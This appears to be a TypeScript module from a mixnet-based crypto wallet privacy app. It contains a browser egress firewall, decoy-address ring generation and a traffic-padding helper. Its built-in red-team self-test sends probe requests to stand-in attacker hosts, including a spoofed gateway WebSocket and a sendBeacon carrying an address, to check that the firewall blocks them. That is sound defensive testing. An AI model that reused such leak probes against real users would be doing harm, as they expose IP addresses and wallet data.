import { getAddress, isHexString, keccak256, solidityPacked } from 'ethers';

export const REGISTRY_ADDRESS = '0xF1EDf8400391f5D3B6164d020F33BF02e4350f41';
export const DEPLOY_TX_HASH = '0xe31da2aecfe59915f81e89daf9900fdd83b33e2f063a000f467d13abe3d40eb9';
export const ATTESTATION_TX_HASH = '0x22cae52c04ea518c93b790ce6413033db19897f01521fe75ff7f385297f8b12e';
export const SPLIT_TRANSFER_TX_HASH = '0x91cc563fecfe2b629b035fbcf991b4f88ae5eb86aefbacdfa0ffe48c79006d6d';
export const SOURCIFY_URL = `https://repo.sourcify.dev/97/${REGISTRY_ADDRESS}`;
export const AUDITOR_ADDRESS = '0xC98302d93a5F851bC31aFC75877432774B9938fF';

export const VERIFIED_CLI_BASELINE = {
  generatedAt: '2026-12-17T08:46:28Z',
  runtime: 'Node.js v24.22.3 + @nymproject/mix-fetch@3.1.2 + mix-dns@0.3.7 + mix-websocket@0.3.7',
  clearnetIp: '117.5.146.240',
  mixnetExitIp: '185.100.86.112',
  nymNodeId: 2900,
  nymLocation: 'FI',
  nymEd25519: '9n3DS4w221bxdvgNyiTepkap7byoAwvMoNGCb21LmMML',
  postBootClearnetSockets: 0,
  tunnelBootMs: 7833,
  readPoolA: 'https://bsc-testnet-rpc.publicnode.com',
  broadcastPoolB: 'https://bsc-testnet.drpc.org',
  flows: [
    {
      flowName: 'BSC Testnet Live Block & Challenge',
      chain: 'BSC Testnet (97)',
      rpcMethod: 'eth_blockNumber (1536B)',
      clearnetMs: 199,
      mixnetMs: 2913,
      result: '#148972841',
    },
    {
      flowName: 'k=8 Persistent Epoch-Pinned Balance Batch',
      chain: 'BSC Testnet (97)',
      rpcMethod: 'eth_getBalance (8x · 1536B)',
      clearnetMs: 424,
      mixnetMs: 1439,
      result: '0.0787 tBNB (1536B)',
    },
    {
      flowName: 'BSC Mainnet Head Verification',
      chain: 'BSC Mainnet (56)',
      rpcMethod: 'eth_blockNumber (1536B)',
      clearnetMs: 194,
      mixnetMs: 10006,
      result: '#139843659',
    },
    {
      flowName: 'opBNB Mainnet L2 Head Verification',
      chain: 'opBNB Mainnet (204)',
      rpcMethod: 'eth_blockNumber (1536B)',
      clearnetMs: 368,
      mixnetMs: 6173,
      result: '#217521020',
    },
    {
      flowName: 'DNS-over-Mixnet RPC Resolution (mixDNS)',
      chain: 'BSC Testnet (97)',
      rpcMethod: 'mixDNS (A record)',
      clearnetMs: 8,
      mixnetMs: 9517,
      result: '172.66.150.162 / 172.66.146.203',
    },
    {
      flowName: 'Live BSC newHeads Stream (MixWebSocket)',
      chain: 'BSC Testnet (97)',
      rpcMethod: 'eth_subscribe("newHeads")',
      clearnetMs: 217,
      mixnetMs: 2070,
      result: '3 blocks (#148972887..#148972889)',
    },
  ],
};

export const CANONICAL_BSC_DECOY_POOL: readonly string[] = [
  '0x0000000000000000000000000000000000001000',
  '0x0000000000000000000000000000000000001004',
  '0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c',
  '0xae13d989daC2f0dEbFf460aC112a837C89BAa7cd',
  '0x10ED43C718714eb63d5aA57B78B54704E256024E',
  '0x55d398326f99059fF775485246999027B3197955',
  '0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d',
  '0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56',
  '0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e81cE82',
  '0x2170Ed0880ac9A755fd29B2688956BD959F933F8',
  '0x7130d2A12B9BCbFAe4f2634d864A1Ee1Ce3Ead9c',
  '0x13f4EA83D0bd40E75C8222255bc855a974568Dd4',
  '0xD99D1c33F9fC3444f8101754aBC46c52416550D1',
  '0xB8c77482e45F1F44dE1745F52C74426C631bDD52',
  '0x337610d27c682E347C9cD60BD4b3b107C9d34dDd',
  '0x64544969ed7EBf5f083679233325356EbE738930',
  '0xFa60D973F7642B748046464e165A65B7323b0DEE',
  '0xed24FC36d5Ee211Ea25A80239Fb8C4Cfd80f12Ee',
  '0x78867BbEeF44f2926bF57DD8C53683b21C291826',
  '0x8BaBbB98678facC7342735486C851ABD7A0d17Ca',
];

export type EgressVector = 'fetch' | 'xhr' | 'websocket' | 'sendBeacon' | 'eventSource' | 'webrtc';

export interface FirewallLogEntry {
  id: number;
  time: string;
  vector: EgressVector;
  target: string;
  action: 'BLOCKED' | 'ALLOWED_NYM_EXCEPTION' | 'ALLOWED_SAME_ORIGIN';
  reason: string;
}

export interface RedTeamProbeResult {
  vector: EgressVector;
  attackName: string;
  target: string;
  blocked: boolean;
  detail: string;
}

export class BrowserEgressFirewall {
  private active = false;
  private seq = 0;
  private allowedGateways = new Set<string>();
  private onLog?: (entry: FirewallLogEntry) => void;

  private origFetch?: typeof window.fetch;
  private origXhrOpen?: typeof XMLHttpRequest.prototype.open;
  private origWS?: typeof WebSocket;
  private origBeacon?: typeof navigator.sendBeacon;
  private origES?: typeof EventSource;
  private origRTC?: typeof RTCPeerConnection;

  constructor(onLog?: (entry: FirewallLogEntry) => void) {
    this.onLog = onLog;
  }

  public syncGateways(hosts: string[]) {
    for (const h of hosts) {
      if (h) this.allowedGateways.add(h.toLowerCase());
    }
  }

  public getGatewayCount(): number {
    return this.allowedGateways.size;
  }

  public isArmed(): boolean {
    return this.active;
  }

  private evaluate(vector: EgressVector, rawTarget: string): { allowed: boolean; action: FirewallLogEntry['action']; reason: string } {
    if (vector === 'webrtc') {
      return {
        allowed: false,
        action: 'BLOCKED',
        reason: 'WebRTC RTCPeerConnection blocked unconditionally (prevents STUN/ICE real-IP leak)',
      };
    }

    if (rawTarget.startsWith('blob:') || rawTarget.startsWith('data:')) {
      return { allowed: true, action: 'ALLOWED_SAME_ORIGIN', reason: 'Local in-memory blob/data URL (smolmix-wasm Worker)' };
    }

    let u: URL;
    try {
      u = new URL(rawTarget, window.location.origin);
    } catch {
      return { allowed: false, action: 'BLOCKED', reason: `Malformed URL blocked (${rawTarget})` };
    }

    if (u.origin.toLowerCase() === window.location.origin.toLowerCase()) {
      return { allowed: true, action: 'ALLOWED_SAME_ORIGIN', reason: 'Strict exact same-origin app route/asset' };
    }

    const host = u.hostname.toLowerCase();
    const proto = u.protocol.toLowerCase();
    const port = u.port;

    if ((vector === 'fetch' || vector === 'xhr') && proto === 'https:' && host === 'validator.nymtech.net' && (port === '' || port === '443') && u.pathname.startsWith('/api/v1/')) {
      return { allowed: true, action: 'ALLOWED_NYM_EXCEPTION', reason: 'Nym Exception #1: validator.nymtech.net/api/v1/* topology discovery' };
    }

    if (vector === 'websocket' && (proto === 'wss:' || proto === 'ws:')) {
      const validPort = port === '9000' || port === '9001';
      if (validPort && this.allowedGateways.has(host)) {
        return { allowed: true, action: 'ALLOWED_NYM_EXCEPTION', reason: `Nym Exception #2: topology-verified Nym Entry Gateway (${host}:${port})` };
      }
      return { allowed: false, action: 'BLOCKED', reason: `Blocked unverified WebSocket host (${host}:${port || 'default'}) — not in live Nym gateway directory` };
    }

    return { allowed: false, action: 'BLOCKED', reason: `Fail-closed firewall blocked clearnet ${vector} egress to ${host}` };
  }

  private emit(vector: EgressVector, target: string, action: FirewallLogEntry['action'], reason: string) {
    this.onLog?.({
      id: ++this.seq,
      time: new Date().toISOString().slice(11, 23),
      vector,
      target,
      action,
      reason,
    });
  }

  public arm() {
    if (this.active || typeof window === 'undefined') return;
    const self = this;
    const win = window as unknown as Record<string, unknown>;

    this.origFetch = window.fetch.bind(window);
    window.fetch = (input: RequestInfo | URL, init?: RequestInit) => {
      const url = typeof input === 'string' ? input : input instanceof URL ? input.toString() : input.url;
      const v = self.evaluate('fetch', url);
      self.emit('fetch', url, v.action, v.reason);
      if (!v.allowed) return Promise.reject(new Error(`[GhostWire Firewall] ${v.reason}`));
      return self.origFetch!(input, init);
    };

    this.origXhrOpen = XMLHttpRequest.prototype.open;
    XMLHttpRequest.prototype.open = function (this: XMLHttpRequest, method: string, url: string | URL, async?: boolean, user?: string | null, pass?: string | null) {
      const target = typeof url === 'string' ? url : url.toString();
      const v = self.evaluate('xhr', target);
      self.emit('xhr', target, v.action, v.reason);
      if (!v.allowed) throw new Error(`[GhostWire Firewall] ${v.reason}`);
      return self.origXhrOpen!.call(this, method, url, async ?? true, user ?? null, pass ?? null);
    } as typeof XMLHttpRequest.prototype.open;

    this.origWS = window.WebSocket;
    const OrigWS = this.origWS;
    const GuardedWS = function (url: string | URL, protocols?: string | string[]) {
      const target = typeof url === 'string' ? url : url.toString();
      const v = self.evaluate('websocket', target);
      self.emit('websocket', target, v.action, v.reason);
      if (!v.allowed) throw new Error(`[GhostWire Firewall] ${v.reason}`);
      return protocols !== undefined ? new OrigWS(url, protocols) : new OrigWS(url);
    } as unknown as typeof WebSocket;
    GuardedWS.prototype = OrigWS.prototype;
    Object.assign(GuardedWS, { CONNECTING: OrigWS.CONNECTING, OPEN: OrigWS.OPEN, CLOSING: OrigWS.CLOSING, CLOSED: OrigWS.CLOSED });
    win.WebSocket = GuardedWS;

    if (typeof navigator.sendBeacon === 'function') {
      this.origBeacon = navigator.sendBeacon.bind(navigator);
      navigator.sendBeacon = (url: string | URL, data?: BodyInit | null) => {
        const target = typeof url === 'string' ? url : url.toString();
        const v = self.evaluate('sendBeacon', target);
        self.emit('sendBeacon', target, v.action, v.reason);
        if (!v.allowed) throw new Error(`[GhostWire Firewall] ${v.reason}`);
        return self.origBeacon!(url, data);
      };
    }

    if (typeof window.EventSource !== 'undefined') {
      this.origES = window.EventSource;
      const OrigES = this.origES;
      const GuardedES = function (url: string | URL, init?: EventSourceInit) {
        const target = typeof url === 'string' ? url : url.toString();
        const v = self.evaluate('eventSource', target);
        self.emit('eventSource', target, v.action, v.reason);
        if (!v.allowed) throw new Error(`[GhostWire Firewall] ${v.reason}`);
        return new OrigES(url, init);
      } as unknown as typeof EventSource;
      GuardedES.prototype = OrigES.prototype;
      win.EventSource = GuardedES;
    }

    if (typeof window.RTCPeerConnection !== 'undefined') {
      this.origRTC = window.RTCPeerConnection;
      const GuardedRTC = function (cfg?: RTCConfiguration) {
        const target = JSON.stringify(cfg?.iceServers ?? [{ urls: 'stun:default' }]);
        const v = self.evaluate('webrtc', target);
        self.emit('webrtc', target, v.action, v.reason);
        throw new Error(`[GhostWire Firewall] ${v.reason}`);
      } as unknown as typeof RTCPeerConnection;
      win.RTCPeerConnection = GuardedRTC;
    }

    this.active = true;
  }

  public disarm() {
    if (!this.active || typeof window === 'undefined') return;
    const win = window as unknown as Record<string, unknown>;
    if (this.origFetch) window.fetch = this.origFetch;
    if (this.origXhrOpen) XMLHttpRequest.prototype.open = this.origXhrOpen;
    if (this.origWS) win.WebSocket = this.origWS;
    if (this.origBeacon) navigator.sendBeacon = this.origBeacon;
    if (this.origES) win.EventSource = this.origES;
    if (this.origRTC) win.RTCPeerConnection = this.origRTC;
    this.active = false;
  }

  public async runSevenVectorRedTeam(): Promise<RedTeamProbeResult[]> {
    const out: RedTeamProbeResult[] = [];

    // 1. Direct clearnet BSC RPC fetch
    try {
      await window.fetch('https://bsc-testnet-rpc.publicnode.com', { method: 'POST', body: '{"jsonrpc":"2.0","id":1,"method":"eth_chainId","params":[]}' });
      out.push({ vector: 'fetch', attackName: 'Direct Clearnet BSC RPC fetch()', target: 'https://bsc-testnet-rpc.publicnode.com', blocked: false, detail: 'LEAKED — clearnet fetch succeeded!' });
    } catch (e) {
      out.push({ vector: 'fetch', attackName: 'Direct Clearnet BSC RPC fetch()', target: 'https://bsc-testnet-rpc.publicnode.com', blocked: true, detail: (e as Error).message });
    }

    // 2. XHR IP probe
    try {
      const xhr = new XMLHttpRequest();
      xhr.open('GET', 'https://api4.ipify.org?format=json', true);
      xhr.abort();
      out.push({ vector: 'xhr', attackName: 'XMLHttpRequest Clearnet IP Exfil', target: 'https://api4.ipify.org?format=json', blocked: false, detail: 'LEAKED — XHR.open allowed!' });
    } catch (e) {
      out.push({ vector: 'xhr', attackName: 'XMLHttpRequest Clearnet IP Exfil', target: 'https://api4.ipify.org?format=json', blocked: true, detail: (e as Error).message });
    }

    // 3. Clearnet WebSocket RPC
    try {
      const ws = new WebSocket('wss://bsc-testnet-rpc.publicnode.com');
      ws.close();
      out.push({ vector: 'websocket', attackName: 'Clearnet BSC WebSocket Bypass', target: 'wss://bsc-testnet-rpc.publicnode.com', blocked: false, detail: 'LEAKED — WebSocket opened!' });
    } catch (e) {
      out.push({ vector: 'websocket', attackName: 'Clearnet BSC WebSocket Bypass', target: 'wss://bsc-testnet-rpc.publicnode.com', blocked: true, detail: (e as Error).message });
    }

    // 4. Audit Fix #1: Trojan Nym Gateway Subdomain Spoof on port 9001!
    try {
      const ws = new WebSocket('wss://evil-nym-gateway.attacker.invalid:9001/');
      ws.close();
      out.push({ vector: 'websocket', attackName: 'Trojan Nym-Gateway Subdomain Spoof (:9001)', target: 'wss://evil-nym-gateway.attacker.invalid:9001/', blocked: false, detail: 'LEAKED — Trojan gateway spoof succeeded!' });
    } catch (e) {
      out.push({ vector: 'websocket', attackName: 'Trojan Nym-Gateway Subdomain Spoof (:9001)', target: 'wss://evil-nym-gateway.attacker.invalid:9001/', blocked: true, detail: (e as Error).message });
    }

    // 5. sendBeacon background telemetry
    try {
      navigator.sendBeacon('https://tracker.clearnet-leak.invalid/ping', 'addr=0x...');
      out.push({ vector: 'sendBeacon', attackName: 'navigator.sendBeacon Telemetry Ping', target: 'https://tracker.clearnet-leak.invalid/ping', blocked: false, detail: 'LEAKED — sendBeacon fired!' });
    } catch (e) {
      out.push({ vector: 'sendBeacon', attackName: 'navigator.sendBeacon Telemetry Ping', target: 'https://tracker.clearnet-leak.invalid/ping', blocked: true, detail: (e as Error).message });
    }

    // 6. EventSource SSE stream
    try {
      const es = new EventSource('https://stream.clearnet-rpc.invalid/events');
      es.close();
      out.push({ vector: 'eventSource', attackName: 'EventSource SSE Metadata Stream', target: 'https://stream.clearnet-rpc.invalid/events', blocked: false, detail: 'LEAKED — EventSource opened!' });
    } catch (e) {
      out.push({ vector: 'eventSource', attackName: 'EventSource SSE Metadata Stream', target: 'https://stream.clearnet-rpc.invalid/events', blocked: true, detail: (e as Error).message });
    }

    // 7. WebRTC STUN real-IP leak
    try {
      const pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:stun.l.google.com:19302' }] });
      pc.close();
      out.push({ vector: 'webrtc', attackName: 'WebRTC STUN/ICE Clearnet IP Leak', target: 'stun:stun.l.google.com:19302', blocked: false, detail: 'LEAKED — RTCPeerConnection created!' });
    } catch (e) {
      out.push({ vector: 'webrtc', attackName: 'WebRTC STUN/ICE Clearnet IP Leak', target: 'stun:stun.l.google.com:19302', blocked: true, detail: (e as Error).message });
    }

    return out;
  }
}

export function generateSaltHex(): string {
  const b = new Uint8Array(32);
  crypto.getRandomValues(b);
  return '0x' + Array.from(b, (x) => x.toString(16).padStart(2, '0')).join('');
}

/**
 * Audit v1.2 Fix #1: Persists the local 32-byte vault salt per epoch in browser localStorage
 * so repeated wallet refreshes / clicks emit the EXACT SAME k-element decoy set (defeating
 * cross-session Intersection Attacks). Never leaves the browser.
 */
export function getOrCreatePersistentEpochSalt(epochId: string): string {
  const key = `ghostwire_epoch_salt_${epochId}`;
  if (typeof window !== 'undefined') {
    try {
      const existing = window.localStorage.getItem(key);
      if (existing && isHexString(existing, 32)) {
        return existing;
      }
      const fresh = generateSaltHex();
      window.localStorage.setItem(key, fresh);
      return fresh;
    } catch {
      return generateSaltHex();
    }
  }
  return generateSaltHex();
}

/**
 * Audit v1.2 Fix #3: Constant-Envelope 1536B JSON-RPC payload padding.
 * Makes single `eth_blockNumber` calls and `k=8` `eth_getBalance` decoy batches
 * identical byte length (1536B) against HTTP payload-size traffic analysis.
 */
export function padJsonRpcConstant(obj: object, envelopeSize = 1536): string {
  const raw = JSON.stringify(obj);
  if (raw.length <= envelopeSize) {
    return raw + ' '.repeat(envelopeSize - raw.length);
  }
  const rem = raw.length % envelopeSize;
  return rem === 0 ? raw : raw + ' '.repeat(envelopeSize - rem);
}

export function samplePoissonDelayBrowser(meanMs = 350, maxMs = 1200): number {
  const buf = new Uint32Array(1);
  crypto.getRandomValues(buf);
  const u = Math.max(1e-6, (buf[0] + 1) / 4294967297);
  return Math.min(maxMs, Math.max(120, Math.round(-Math.log(u) * meanMs)));
}

export function buildEpochPinnedRingBrowser(targetAddress: string, saltHex: string, epochId: string, k: number) {
  if (!isHexString(saltHex, 32)) throw new Error('Salt must be 32 bytes');
  const target = getAddress(targetAddress.toLowerCase());
  const pool = CANONICAL_BSC_DECOY_POOL.map((a) => getAddress(a.toLowerCase())).filter(
    (a) => a.toLowerCase() !== target.toLowerCase()
  );
  const clampedK = Math.max(2, Math.min(16, k, pool.length + 1));

  const scored = pool.map((cand) => ({
    addr: cand,
    score: keccak256(solidityPacked(['bytes32', 'string', 'address', 'address'], [saltHex, epochId, target, cand])),
  }));
  scored.sort((a, b) => (a.score < b.score ? -1 : a.score > b.score ? 1 : 0));

  const ring = [target, ...scored.slice(0, clampedK - 1).map((x) => x.addr)];
  const sortedCanonical = [...ring].sort((a, b) => a.toLowerCase().localeCompare(b.toLowerCase()));
  const ringFingerprint = keccak256(solidityPacked(['string', 'address[]'], [epochId, sortedCanonical]));
  const shuffled = [...ring];
  for (let i = shuffled.length - 1; i > 0; i--) {
    const range = i + 1;
    const limit = Math.floor(0x100000000 / range) * range;
    const buf = new Uint32Array(1);
    let r = 0;
    do {
      crypto.getRandomValues(buf);
      r = buf[0];
    } while (r >= limit);
    const j = r % range;
    [shuffled[i], shuffled[j]] = [shuffled[j], shuffled[i]];
  }

  return {
    k: clampedK,
    epochId,
    ringFingerprint,
    targetIndex: shuffled.findIndex((a) => a.toLowerCase() === target.toLowerCase()),
    shuffledAddresses: shuffled,
    entropyBits: Number(Math.log2(clampedK).toFixed(3)),
  };
}

export function simulateIntersectionBrowser(targetAddress: string, k: number, refreshes: number) {
  const target = getAddress(targetAddress.toLowerCase());
  const salt = generateSaltHex();
  const epochId = '2026-W51';
  const pool = CANONICAL_BSC_DECOY_POOL.map((a) => getAddress(a.toLowerCase())).filter(
    (a) => a.toLowerCase() !== target.toLowerCase()
  );

  let naiveSet: Set<string> | null = null;
  let pinnedSet: Set<string> | null = null;
  let sampleRing: ReturnType<typeof buildEpochPinnedRingBrowser> | null = null;

  for (let r = 0; r < refreshes; r++) {
    const copy = [...pool];
    const rnd = new Uint32Array(copy.length);
    crypto.getRandomValues(rnd);
    for (let i = copy.length - 1; i > 0; i--) {
      const j = rnd[i] % (i + 1);
      [copy[i], copy[j]] = [copy[j], copy[i]];
    }
    const b1 = new Set<string>([target, ...copy.slice(0, k - 1)]);
    if (naiveSet === null) {
      naiveSet = b1;
    } else {
      const next = new Set<string>();
      for (const x of naiveSet) if (b1.has(x)) next.add(x);
      naiveSet = next;
    }

    const ring = buildEpochPinnedRingBrowser(target, salt, epochId, k);
    sampleRing = ring;
    const b2 = new Set<string>(ring.shuffledAddresses);
    if (pinnedSet === null) {
      pinnedSet = b2;
    } else {
      const next = new Set<string>();
      for (const x of pinnedSet) if (b2.has(x)) next.add(x);
      pinnedSet = next;
    }
  }

  const naiveSize = naiveSet?.size ?? 1;
  const pinnedSize = pinnedSet?.size ?? k;

  return {
    k,
    refreshes,
    naiveSize,
    naiveEntropyBits: Number(Math.log2(Math.max(1, naiveSize)).toFixed(3)),
    pinnedSize,
    pinnedEntropyBits: Number(Math.log2(Math.max(1, pinnedSize)).toFixed(3)),
    sampleRing,
  };
}
